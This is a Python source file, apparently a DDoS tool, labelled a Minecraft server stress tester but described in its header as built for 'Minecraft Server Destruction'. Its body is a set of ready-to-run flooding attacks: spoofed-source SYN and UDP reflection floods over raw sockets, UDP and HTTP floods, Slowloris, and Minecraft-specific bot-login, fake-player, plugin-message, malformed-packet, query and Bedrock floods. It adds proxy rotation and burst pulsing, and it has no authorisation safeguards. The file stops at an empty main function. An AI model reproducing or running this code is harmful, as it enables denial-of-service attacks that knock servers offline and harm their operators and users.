#made by VietHoang - ULTRA UPGRADED VERSION
# Optimized for Maximum Performance & Minecraft Server Destruction
# Features: Multi-mode attacks, Async I/O, Proxy Support, Advanced MC Protocols

import socket
import threading
import time
import random
import sys
import argparse
import struct
import os
import asyncio
import concurrent.futures
from datetime import datetime
from collections import deque

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

# Check for root privileges for Raw Sockets
IS_ROOT = False
if hasattr(os, 'geteuid'):
    IS_ROOT = os.geteuid() == 0

class ProxyManager:
    """Manage SOCKS5/HTTP proxies"""
    def __init__(self, proxy_file=None):
        self.proxies = []
        self.current_index = 0
        if proxy_file and os.path.exists(proxy_file):
            self.load_proxies(proxy_file)
    
    def load_proxies(self, filepath):
        try:
            with open(filepath, 'r') as f:
                for line in f:
                    line = line.strip()
                    if line and ':' in line:
                        parts = line.split(':')
                        if len(parts) >= 2:
                            self.proxies.append((parts[0], int(parts[1])))
            print(f"{Colors.GREEN}[+] Loaded {len(self.proxies)} proxies{Colors.RESET}")
        except Exception as e:
            print(f"{Colors.RED}[!] Failed to load proxies: {e}{Colors.RESET}")
    
    def get_proxy(self):
        if not self.proxies:
            return None
        proxy = self.proxies[self.current_index % len(self.proxies)]
        self.current_index += 1
        return proxy
    
    def has_proxies(self):
        return len(self.proxies) > 0

class BotNameManager:
    """Manage custom bot names"""
    def __init__(self, names_file=None):
        self.names = []
        self.prefixes = ['Bot_', 'Player_', 'User_', 'MC_', 'Pro_', 'xX_', 'The_', 'Dark_', 'Shadow_', 'Fire_']
        self.suffixes = ['_YT', '_VN', '_Pro', '_2024', '_TTV', '_xX', '_HD', '_Gaming', '']
        
        if names_file and os.path.exists(names_file):
            self.load_names(names_file)
    
    def load_names(self, filepath):
        try:
            with open(filepath, 'r') as f:
                for line in f:
                    name = line.strip()
                    if name and len(name) <= 16:
                        self.names.append(name)
            print(f"{Colors.GREEN}[+] Loaded {len(self.names)} custom bot names{Colors.RESET}")
        except Exception as e:
            print(f"{Colors.RED}[!] Failed to load names: {e}{Colors.RESET}")
    
    def get_name(self):
        if self.names:
            return random.choice(self.names)
        # Generate random realistic name
        chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_'
        prefix = random.choice(self.prefixes) if random.random() > 0.5 else ''
        suffix = random.choice(self.suffixes) if random.random() > 0.5 else ''
        core_len = random.randint(4, 10 - len(prefix) - len(suffix))
        core = ''.join(random.choice(chars) for _ in range(max(3, core_len)))
        return (prefix + core + suffix)[:16]

class AdvancedDDoSTest:
    def __init__(self, target_ip, target_port, threads, duration, attack_mode, 
                 pulse_mode=False, max_pps=0, proxy_file=None, names_file=None):
        self.target_ip = target_ip
        self.target_port = target_port
        self.threads = threads
        self.duration = duration
        self.attack_mode = attack_mode
        self.pulse_mode = pulse_mode
        self.max_pps = max_pps
        
        # Managers
        self.proxy_manager = ProxyManager(proxy_file)
        self.name_manager = BotNameManager(names_file)
        
        # Stats - Thread-safe with lock
        self.stats_lock = threading.Lock()
        self.total_packets = 0
        self.total_bytes = 0
        self.connections_success = 0
        self.connections_failed = 0
        self.running = False
        self.start_time = None
        self.is_pulsing_active = True
        self.last_packets = 0
        self.last_time = 0
        
        # Held connections for Fake Player Flood
        self.held_connections = deque(maxlen=5000)
        
        # Determine Raw Socket capability
        self.use_raw = IS_ROOT and attack_mode in ['tcp-syn', 'reflection', 'mixed', 'amplify']
        
        # Resources for Smart HTTP
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148',
        ]
        self.referers = [
            'https://www.google.com/', 'https://www.facebook.com/',
            'https://twitter.com/', 'https://www.youtube.com/',
            'https://minecraft.net/', 'https://www.curseforge.com/'
        ]
        self.paths = ['/', '/login', '/api/v1/status', '/search?q=query', '/admin', '/static/style.css']
        self.accept_encodings = ['gzip, deflate, br', 'gzip, deflate', 'identity']
        self.accept_languages = ['en-US,en;q=0.9', 'vi-VN,vi;q=0.9,en;q=0.8', 'ja-JP,ja;q=0.9']
        
        # Minecraft Protocol Versions
        self.mc_protocols = {
            '1.8': 47, '1.12.2': 340, '1.16.5': 754, '1.18.2': 758,
            '1.19.4': 762, '1.20.1': 763, '1.20.4': 765, '1.21': 767,
            'fake_future': 999, 'fake_old': 1
        }

    def update_stats(self, packets=0, bytes_sent=0, success=0, failed=0):
        """Thread-safe stats update"""
        with self.stats_lock:
            self.total_packets += packets
            self.total_bytes += bytes_sent
            self.connections_success += success
            self.connections_failed += failed

    def checksum(self, msg):
        """Calculate Checksum for Raw Packets"""
        s = 0
        for i in range(0, len(msg), 2):
            if i + 1 < len(msg):
                w = (msg[i] << 8) + msg[i+1]
            else:
                w = msg[i] << 8
            s = s + w
        s = (s >> 16) + (s & 0xffff)
        s = s + (s >> 16)
        s = ~s & 0xffff
        return s

    def create_ip_header(self, source_ip, dest_ip, protocol=socket.IPPROTO_TCP, payload_len=0):
        """Create IP Header for Raw Sockets"""
        ihl = 5
        version = 4
        tos = 0
        tot_len = 20 + payload_len
        id = random.randint(1, 65535)
        frag_off = 0
        ttl = random.randint(64, 128)
        check = 0
        saddr = socket.inet_aton(source_ip)
        daddr = socket.inet_aton(dest_ip)
        ihl_version = (version << 4) + ihl
        return struct.pack('!BBHHHBBH4s4s', ihl_version, tos, tot_len, id, frag_off, ttl, protocol, check, saddr, daddr)

    def create_tcp_syn_header(self, source_ip, dest_ip, dest_port):
        """Create TCP SYN Header"""
        source = random.randint(1024, 65535)
        seq = random.randint(0, 4294967295)
        ack_seq = 0
        doff = 5
        fin, syn, rst, psh, ack, urg = 0, 1, 0, 0, 0, 0
        window = socket.htons(65535)
        check = 0
        urg_ptr = 0
        offset_res = (doff << 4) + 0
        tcp_flags = syn + (fin + (rst + (psh + (ack + (urg << 5) << 1) << 1) << 1) << 1) << 1
        tcp_header = struct.pack('!HHLLBBHHH', source, dest_port, seq, ack_seq, offset_res, tcp_flags, window, check, urg_ptr)
        
        source_address = socket.inet_aton(source_ip)
        dest_address = socket.inet_aton(dest_ip)
        psh = struct.pack('!4s4sBBH', source_address, dest_address, 0, socket.IPPROTO_TCP, len(tcp_header))
        psh = psh + tcp_header
        tcp_check = self.checksum(psh)
        
        return struct.pack('!HHLLBBH', source, dest_port, seq, ack_seq, offset_res, tcp_flags, window) + struct.pack('H', tcp_check) + struct.pack('!H', urg_ptr)
    
    def generate_random_ip(self):
        """Generate random public IP"""
        while True:
            ip = f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            # Exclude private/reserved ranges
            if not (ip.startswith('10.') or ip.startswith('192.168.') or 
                    ip.startswith('127.') or ip.startswith('172.16.') or
                    ip.startswith('0.') or ip.startswith('224.')):
                return ip

    def print_banner(self):
        banner = f"""
{Colors.RED}╔══════════════════════════════════════════════════════════════════════╗
║  {Colors.BOLD}██╗   ██╗██╗███████╗████████╗██╗  ██╗ ██████╗  █████╗ ███╗   ██╗ ██████╗{Colors.RESET}{Colors.RED} ║
║  {Colors.BOLD}██║   ██║██║██╔════╝╚══██╔══╝██║  ██║██╔═══██╗██╔══██╗████╗  ██║██╔════╝{Colors.RESET}{Colors.RED} ║
║  {Colors.BOLD}██║   ██║██║█████╗     ██║   ███████║██║   ██║███████║██╔██╗ ██║██║  ███╗{Colors.RESET}{Colors.RED} ║
║  {Colors.BOLD}╚██╗ ██╔╝██║██╔══╝     ██║   ██╔══██║██║   ██║██╔══██║██║╚██╗██║██║   ██║{Colors.RESET}{Colors.RED} ║
║  {Colors.BOLD} ╚████╔╝ ██║███████╗   ██║   ██║  ██║╚██████╔╝██║  ██║██║ ╚████║╚██████╔╝{Colors.RESET}{Colors.RED} ║
║  {Colors.BOLD}  ╚═══╝  ╚═╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝{Colors.RESET}{Colors.RED} ║
║                  {Colors.CYAN}★ ULTRA MINECRAFT SERVER STRESS TESTER ★{Colors.RED}                  ║
╚══════════════════════════════════════════════════════════════════════╝{Colors.RESET}
"""
        print(banner)
        print(f"{Colors.YELLOW}{'─'*74}{Colors.RESET}")
        print(f"  {Colors.BOLD}Target:{Colors.RESET} {Colors.RED}{self.target_ip}:{self.target_port}{Colors.RESET}")
        print(f"  {Colors.BOLD}Mode:{Colors.RESET} {Colors.CYAN}{self.attack_mode.upper()}{Colors.RESET} | {Colors.BOLD}Threads:{Colors.RESET} {Colors.GREEN}{self.threads}{Colors.RESET} | {Colors.BOLD}Duration:{Colors.RESET} {Colors.MAGENTA}{self.duration}s{Colors.RESET}")
        print(f"  {Colors.BOLD}Pulse:{Colors.RESET} {'🔥 ON' if self.pulse_mode else '❌ OFF'} | {Colors.BOLD}Proxies:{Colors.RESET} {len(self.proxy_manager.proxies) if self.proxy_manager.has_proxies() else 'None'}")
        
        if self.use_raw:
            print(f"  {Colors.GREEN}✓ Root Privileges - Raw Sockets ENABLED{Colors.RESET}")
        else:
            print(f"  {Colors.YELLOW}! Standard Mode - Raw Sockets DISABLED{Colors.RESET}")
        print(f"{Colors.YELLOW}{'─'*74}{Colors.RESET}\n")

    # ============== MINECRAFT PROTOCOL HELPERS ==============
    @staticmethod
    def write_varint(val):
        """Write VarInt for MC Protocol"""
        data = b''
        while True:
            byte = val & 0x7F
            val >>= 7
            if val != 0:
                byte |= 0x80
            data += bytes([byte])
            if val == 0:
                break
        return data
    
    @staticmethod
    def write_string(text):
        """Write MC String (VarInt length + UTF-8)"""
        encoded = text.encode('utf-8')
        return AdvancedDDoSTest.write_varint(len(encoded)) + encoded
    
    def create_handshake(self, next_state, proto_ver):
        """Create MC Handshake Packet"""
        port_bytes = struct.pack('>H', self.target_port)
        data = b'\x00' + self.write_varint(proto_ver) + self.write_string(self.target_ip) + port_bytes + self.write_varint(next_state)
        return self.write_varint(len(data)) + data
    
    def create_login_start(self, username):
        """Create MC Login Start Packet"""
        data = b'\x00' + self.write_string(username)
        return self.write_varint(len(data)) + data
    
    def create_plugin_message(self, channel, payload):
        """Create MC Plugin Message Packet (0x17 for 1.13+)"""
        data = b'\x17' + self.write_string(channel) + payload
        return self.write_varint(len(data)) + data

    # ============== ATTACK METHODS ==============
    
    def pulse_controller(self):
        """Controls traffic bursts"""
        while self.running:
            self.is_pulsing_active = True
            time.sleep(10)  # 10s blast
            self.is_pulsing_active = False
            time.sleep(5)   # 5s cooldown

    def udp_flood_optimized(self):
        """High Performance UDP Flood"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        target = (self.target_ip, self.target_port)
        payloads = [os.urandom(1400) for _ in range(10)]
        local_packets = 0
        local_bytes = 0
        send = sock.sendto
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                payload = payloads[local_packets % 10]
                for _ in range(100):
                    send(payload, target)
                    local_packets += 1
                local_bytes += 1400 * 100
                
                if local_packets >= 2000:
                    self.update_stats(packets=local_packets, bytes_sent=local_bytes)
                    local_packets = 0
                    local_bytes = 0
            except:
                pass
        sock.close()
    
    def turbo_flood(self):
        """TURBO MODE: Maximum PPS UDP Flood"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payloads = [os.urandom(1400) for _ in range(10)]
        target = (self.target_ip, self.target_port)
        local_packets = 0
        local_bytes = 0
        send = sock.sendto
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                payload = payloads[local_packets % 10]
                for _ in range(500):  # Massive burst
                    send(payload, target)
                    local_packets += 1
                local_bytes += 1400 * 500
                
                if local_packets >= 5000:
                    self.update_stats(packets=local_packets, bytes_sent=local_bytes)
                    local_packets = 0
                    local_bytes = 0
            except:
                pass
        sock.close()
    
    def tcp_syn_flood_raw(self):
        """True TCP SYN Flood using Raw Sockets"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            return

        local_packets = 0
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                for _ in range(50):
                    source_ip = self.generate_random_ip()
                    ip_header = self.create_ip_header(source_ip, self.target_ip, payload_len=20)
                    tcp_header = self.create_tcp_syn_header(source_ip, self.target_ip, self.target_port)
                    packet = ip_header + tcp_header
                    s.sendto(packet, (self.target_ip, 0))
                    local_packets += 1
                
                if local_packets >= 1000:
                    self.update_stats(packets=local_packets, bytes_sent=local_packets * 60)
                    local_packets = 0
            except:
                pass
        s.close()
    
    def tcp_connect_flood(self):
        """Standard TCP Connect Flood"""
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect((self.target_ip, self.target_port))
                s.close()
                self.update_stats(packets=1, success=1)
            except:
                self.update_stats(failed=1)

    def smart_http_flood(self):
        """Smart HTTP Flood with Randomized Headers"""
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((self.target_ip, self.target_port))
                
                method = random.choice(['GET', 'POST', 'HEAD', 'OPTIONS'])
                path = random.choice(self.paths)
                
                payload = f"{method} {path} HTTP/1.1\r\n"
                payload += f"Host: {self.target_ip}\r\n"
                payload += f"User-Agent: {random.choice(self.user_agents)}\r\n"
                payload += f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                payload += f"Accept-Language: {random.choice(self.accept_languages)}\r\n"
                payload += f"Accept-Encoding: {random.choice(self.accept_encodings)}\r\n"
                payload += f"Referer: {random.choice(self.referers)}\r\n"
                payload += "Connection: keep-alive\r\n"
                
                if method == 'POST':
                    body = f"data={os.urandom(50).hex()}"
                    payload += f"Content-Type: application/x-www-form-urlencoded\r\n"
                    payload += f"Content-Length: {len(body)}\r\n\r\n{body}"
                else:
                    payload += "\r\n"
                
                s.send(payload.encode())
                s.close()
                self.update_stats(packets=1, bytes_sent=len(payload), success=1)
            except:
                self.update_stats(failed=1)

    # ============== MINECRAFT SPECIFIC ATTACKS ==============

    def minecraft_bot_flood(self):
        """Advanced Minecraft Bot/Login Flood"""
        protocols = list(self.mc_protocols.values())
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3)
                s.connect((self.target_ip, self.target_port))
                
                proto = random.choice(protocols)
                username = self.name_manager.get_name()
                
                # Send Handshake + Login Start
                handshake = self.create_handshake(2, proto)  # Next state = 2 (Login)
                login_start = self.create_login_start(username)
                
                s.send(handshake + login_start)
                
                self.update_stats(packets=2, bytes_sent=len(handshake) + len(login_start), success=1)
                s.close()
            except:
                self.update_stats(failed=1)

    def minecraft_motd_spam(self):
        """Minecraft Status/Ping Spam (MOTD Flood)"""
        protocols = list(self.mc_protocols.values())
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((self.target_ip, self.target_port))
                
                proto = random.choice(protocols)
                handshake = self.create_handshake(1, proto)  # Next state = 1 (Status)
                status_request = b'\x01\x00'  # Status Request Packet
                
                s.send(handshake + status_request)
                self.update_stats(packets=2, bytes_sent=len(handshake) + 2, success=1)
                s.close()
            except:
                self.update_stats(failed=1)

    def minecraft_fake_players(self):
        """Hold Fake Player Connections (Resource Exhaustion)"""
        protocols = list(self.mc_protocols.values())
        keep_alive_interval = 15  # Seconds
        last_keepalive = time.time()
        
        local_sockets = []
        max_local = 100  # Connections per thread
        
        while self.running:
            # Create new connections
            while len(local_sockets) < max_local and self.is_pulsing_active:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    s.setblocking(False)
                    try:
                        s.connect((self.target_ip, self.target_port))
                    except BlockingIOError:
                        pass
                    
                    # Re-enable blocking for sending
                    s.setblocking(True)
                    s.settimeout(3)
                    
                    proto = random.choice(protocols)
                    username = self.name_manager.get_name()
                    
                    handshake = self.create_handshake(2, proto)
                    login_start = self.create_login_start(username)
                    s.send(handshake + login_start)
                    
                    local_sockets.append({'sock': s, 'created': time.time()})
                    self.update_stats(packets=2, bytes_sent=len(handshake) + len(login_start), success=1)
                except:
                    self.update_stats(failed=1)
            
            # Send keep-alive to all sockets
            if time.time() - last_keepalive > keep_alive_interval:
                for conn in list(local_sockets):
                    try:
                        # Send random data to keep connection alive
                        conn['sock'].send(os.urandom(10))
                    except:
                        try:
                            conn['sock'].close()
                        except:
                            pass
                        local_sockets.remove(conn)
                last_keepalive = time.time()
            
            # Cleanup if pulse paused
            if not self.is_pulsing_active:
                for conn in local_sockets:
                    try:
                        conn['sock'].close()
                    except:
                        pass
                local_sockets.clear()
            
            time.sleep(0.5)
        
        # Cleanup on exit
        for conn in local_sockets:
            try:
                conn['sock'].close()
            except:
                pass

    def minecraft_plugin_flood(self):
        """Plugin Message Flood (Stress Proxy/Plugin Systems)"""
        # Common plugin channels
        channels = [
            'minecraft:brand', 'bungeecord:main', 'velocity:player_info',
            'MC|Brand', 'BungeeCord', 'fml:loginwrapper', 'forge:tier_sorting',
            'minecraft:register', 'minecraft:unregister'
        ]
        
        protocols = [762, 763, 765, 767]  # Modern versions only
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3)
                s.connect((self.target_ip, self.target_port))
                
                proto = random.choice(protocols)
                username = self.name_manager.get_name()
                
                # Handshake + Login
                handshake = self.create_handshake(2, proto)
                login_start = self.create_login_start(username)
                s.send(handshake + login_start)
                
                # Try to send plugin messages
                time.sleep(0.1)
                for _ in range(5):
                    channel = random.choice(channels)
                    payload = os.urandom(random.randint(50, 500))
                    plugin_msg = self.create_plugin_message(channel, payload)
                    try:
                        s.send(plugin_msg)
                        self.update_stats(packets=1, bytes_sent=len(plugin_msg))
                    except:
                        break
                
                s.close()
                self.update_stats(packets=2, bytes_sent=len(handshake) + len(login_start), success=1)
            except:
                self.update_stats(failed=1)

    def minecraft_handshake_amplify(self):
        """Handshake Amplification Attack (Half-Open Connections)"""
        protocols = list(self.mc_protocols.values())
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            
            # Create multiple rapid connections without completing handshake
            for _ in range(10):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.5)
                    s.connect((self.target_ip, self.target_port))
                    
                    proto = random.choice(protocols)
                    
                    # Send handshake but with slightly malformed data
                    # This forces the server to process and potentially allocate resources
                    handshake = self.create_handshake(2, proto)
                    
                    # Send multiple partial handshakes
                    for _ in range(3):
                        s.send(handshake)
                    
                    self.update_stats(packets=3, bytes_sent=len(handshake) * 3, success=1)
                    s.close()
                except:
                    self.update_stats(failed=1)

    def minecraft_malformed_packets(self):
        """Send Malformed Packets to Stress Parser"""
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((self.target_ip, self.target_port))
                
                # Various malformed packet types
                malformed_packets = [
                    # Huge VarInt length
                    b'\xff\xff\xff\xff\x0f\x00',
                    # Negative length
                    b'\x80\x80\x80\x80\x08',
                    # Zero packet but with payload
                    b'\x00' + os.urandom(100),
                    # Invalid packet ID with huge claimed size
                    b'\xff\x01' + os.urandom(200),
                    # Partial handshake
                    b'\x10\x00\xff',
                    # Random garbage
                    os.urandom(random.randint(50, 500)),
                ]
                
                packet = random.choice(malformed_packets)
                
                for _ in range(5):
                    s.send(packet)
                    self.update_stats(packets=1, bytes_sent=len(packet))
                
                s.close()
                self.update_stats(success=1)
            except:
                self.update_stats(failed=1)

    def minecraft_query_flood(self):
        """Minecraft Query Protocol Flood (UDP)"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        target = (self.target_ip, self.target_port)
        
        # Query challenge request
        magic = b'\xfe\xfd'
        handshake_type = b'\x09'
        stat_type = b'\x00'
        session_id = struct.pack('>I', random.randint(1, 0x0FFFFFFF))
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                for _ in range(50):
                    # Handshake request
                    packet = magic + handshake_type + session_id
                    sock.sendto(packet, target)
                    
                    # Full stat request (with random challenge token)
                    challenge = struct.pack('>I', random.randint(0, 0xFFFFFFFF))
                    packet = magic + stat_type + session_id + challenge + b'\x00\x00\x00\x00'
                    sock.sendto(packet, target)
                    
                    self.update_stats(packets=2, bytes_sent=len(packet) * 2)
            except:
                pass
        sock.close()

    def minecraft_bedrock_flood(self):
        """Bedrock/Raknet Protocol Flood (UDP)"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        target = (self.target_ip, self.target_port)
        
        # Raknet magic bytes
        raknet_magic = bytes([0x00, 0xff, 0xff, 0x00, 0xfe, 0xfe, 0xfe, 0xfe, 0xfd, 0xfd, 0xfd, 0xfd, 0x12, 0x34, 0x56, 0x78])
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                for _ in range(100):
                    # Unconnected Ping (0x01)
                    timestamp = struct.pack('>Q', int(time.time() * 1000))
                    client_guid = struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))
                    packet = b'\x01' + timestamp + raknet_magic + client_guid
                    sock.sendto(packet, target)
                    
                    # Open Connection Request 1 (0x05)
                    mtu_size = random.choice([1400, 1200, 576])
                    padding = b'\x00' * (mtu_size - 46)
                    packet = b'\x05' + raknet_magic + b'\x0b' + padding  # Protocol version 11
                    sock.sendto(packet, target)
                    
                    self.update_stats(packets=2, bytes_sent=50 + mtu_size)
            except:
                pass
        sock.close()

    def slowloris_enhanced(self):
        """Enhanced Slowloris"""
        sockets = []
        max_conns = 150
        
        while self.running:
            while len(sockets) < max_conns and self.is_pulsing_active:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((self.target_ip, self.target_port))
                    s.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\n".encode())
                    s.send(f"Host: {self.target_ip}\r\n".encode())
                    s.send(f"User-Agent: {random.choice(self.user_agents)}\r\n".encode())
                    sockets.append(s)
                except:
                    break
            
            for s in list(sockets):
                try:
                    s.send(f"X-a: {random.randint(1, 99999)}\r\n".encode())
                except:
                    sockets.remove(s)
            
            if not self.is_pulsing_active:
                for s in sockets:
                    try:
                        s.close()
                    except:
                        pass
                sockets.clear()
            
            self.update_stats(packets=len(sockets))
            time.sleep(5)

    def create_udp_header(self, src_port, dest_port, payload_len):
        """Create UDP Header for Raw Sockets"""
        length = 8 + payload_len
        return struct.pack('!HHHH', src_port, dest_port, length, 0)

    def udp_reflection_flood(self):
        """Fake Reflection Flood"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            return

        ref_ports = [53, 123, 1900, 389, 11211, 27015]
        local_packets = 0
        
        while self.running:
            if not self.is_pulsing_active:
                time.sleep(0.1)
                continue
            try:
                source_ip = self.generate_random_ip()
                ref_port = random.choice(ref_ports)
                payload = os.urandom(100)
                
                ip_header = self.create_ip_header(source_ip, self.target_ip, socket.IPPROTO_UDP, 8 + len(payload))
                udp_header = self.create_udp_header(ref_port, self.target_port, len(payload))
                packet = ip_header + udp_header + payload
                
                for _ in range(20):
                    s.sendto(packet, (self.target_ip, 0))
                    local_packets += 1
                
                if local_packets >= 500:
                    self.update_stats(packets=local_packets, bytes_sent=local_packets * len(packet))
                    local_packets = 0
            except:
                pass
        s.close()

    def check_connection(self):
        """Check if target is reachable"""
        print(f"{Colors.BLUE}[*] Checking target reachability...{Colors.RESET}")
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            result = s.connect_ex((self.target_ip, self.target_port))
            s.close()
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] Target {self.target_ip}:{self.target_port} is ONLINE!{Colors.RESET}\n")
                return True
            else:
                print(f"{Colors.YELLOW}[!] Target may be behind firewall or filtered (Code: {result}){Colors.RESET}\n")
                return False
        except Exception as e:
            print(f"{Colors.RED}[✗] Connection Check Failed: {e}{Colors.RESET}\n")
            return False

    def print_progress(self):
        now = time.time()
        elapsed = now - self.start_time if self.start_time else 1
        
        # Calculate realtime PPS
        delta_time = now - self.last_time if self.last_time > 0 else elapsed
        delta_packets = self.total_packets - self.last_packets
        current_pps = delta_packets / delta_time if delta_time > 0 else 0
        
        self.last_time = now
        self.last_packets = self.total_packets
        
        mbps = (self.total_bytes * 8 / 1_000_000) / elapsed if elapsed > 0 else 0
        
        status = f"{Colors.GREEN}🔥 ACTIVE{Colors.RESET}" if self.is_pulsing_active else f"{Colors.YELLOW}⏸ PAUSED{Colors.RESET}"
        success_rate = (self.connections_success / max(1, self.connections_success + self.connections_failed)) * 100
        
        line = f"\r{Colors.CYAN}[{int(elapsed)}s/{self.duration}s]{Colors.RESET} {status} | "
        line += f"Pkts: {Colors.YELLOW}{self.total_packets:,}{Colors.RESET} | "
        line += f"PPS: {Colors.MAGENTA}{current_pps:,.0f}{Colors.RESET} | "
        line += f"{Colors.RED}{mbps:.2f} Mbps{Colors.RESET} | "
        line += f"Data: {Colors.WHITE}{self.total_bytes / 1024 / 1024:.2f} MB{Colors.RESET} | "
        line += f"Rate: {Colors.GREEN}{success_rate:.1f}%{Colors.RESET}"
        
        sys.stdout.write(line + "    ")
        sys.stdout.flush()

    def run(self):
        self.print_banner()
        self.check_connection()
        
        # Define all attack methods
        methods = {
            # Basic Methods
            'udp': self.udp_flood_optimized,
            'turbo': self.turbo_flood,
            'tcp-syn': self.tcp_syn_flood_raw if self.use_raw else self.tcp_connect_flood,
            'tcp': self.tcp_connect_flood,
            'http': self.smart_http_flood,
            'slowloris': self.slowloris_enhanced,
            'reflection': self.udp_reflection_flood if self.use_raw else self.udp_flood_optimized,
            
            # Minecraft Specific
            'minecraft': self.minecraft_bot_flood,
            'mc-bot': self.minecraft_bot_flood,
            'mc-motd': self.minecraft_motd_spam,
            'mc-fake': self.minecraft_fake_players,
            'mc-plugin': self.minecraft_plugin_flood,
            'mc-amplify': self.minecraft_handshake_amplify,
            'mc-malform': self.minecraft_malformed_packets,
            'mc-query': self.minecraft_query_flood,
            'mc-bedrock': self.minecraft_bedrock_flood,
        }
        
        # MC Mixed mode - all MC attacks
        mc_methods = [
            self.minecraft_bot_flood, self.minecraft_motd_spam, 
            self.minecraft_fake_players, self.minecraft_plugin_flood,
            self.minecraft_handshake_amplify, self.minecraft_malformed_packets
        ]
        
        print(f"{Colors.GREEN}[*] Launching {self.threads} threads ({self.attack_mode.upper()})...{Colors.RESET}")
        self.running = True
        self.start_time = time.time()
        
        if self.pulse_mode:
            threading.Thread(target=self.pulse_controller, daemon=True).start()

        threads = []
        
        if self.attack_mode == 'mixed':
            # All methods mixed
            all_methods = list(methods.values())
            for i in range(self.threads):
                method = all_methods[i % len(all_methods)]
                t = threading.Thread(target=method, daemon=True)
                t.start()
                threads.append(t)
        elif self.attack_mode == 'mc-mixed':
            # All MC methods
            for i in range(self.threads):
                method = mc_methods[i % len(mc_methods)]
                t = threading.Thread(target=method, daemon=True)
                t.start()
                threads.append(t)
        else:
            target_func = methods.get(self.attack_mode, self.udp_flood_optimized)
            for _ in range(self.threads):
                t = threading.Thread(target=target_func, daemon=True)
                t.start()
                threads.append(t)
        
        try:
            while time.time() - self.start_time < self.duration:
                self.print_progress()
                time.sleep(0.5)
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[!] Interrupted by user{Colors.RESET}")
        
        self.running = False
        
        # Final Stats
        elapsed = time.time() - self.start_time
        print(f"\n\n{Colors.GREEN}{'='*60}{Colors.RESET}")
        print(f"{Colors.BOLD}ATTACK COMPLETE - FINAL STATISTICS{Colors.RESET}")
        print(f"{Colors.GREEN}{'='*60}{Colors.RESET}")
        print(f"  Duration: {elapsed:.1f} seconds")
        print(f"  Total Packets: {Colors.YELLOW}{self.total_packets:,}{Colors.RESET}")
        print(f"  Total Data: {Colors.CYAN}{self.total_bytes / 1024 / 1024:.2f} MB{Colors.RESET}")
        print(f"  Average PPS: {Colors.MAGENTA}{self.total_packets / elapsed:,.0f}{Colors.RESET}")
        print(f"  Average Mbps: {Colors.RED}{(self.total_bytes * 8 / 1_000_000) / elapsed:.2f}{Colors.RESET}")
        print(f"  Connections: {Colors.GREEN}{self.connections_success:,} success{Colors.RESET} / {Colors.RED}{self.connections_failed:,} failed{Colors.RESET}")
        print(f"{Colors.GREEN}{'='*60}{Colors.RESET}\n")

def main():
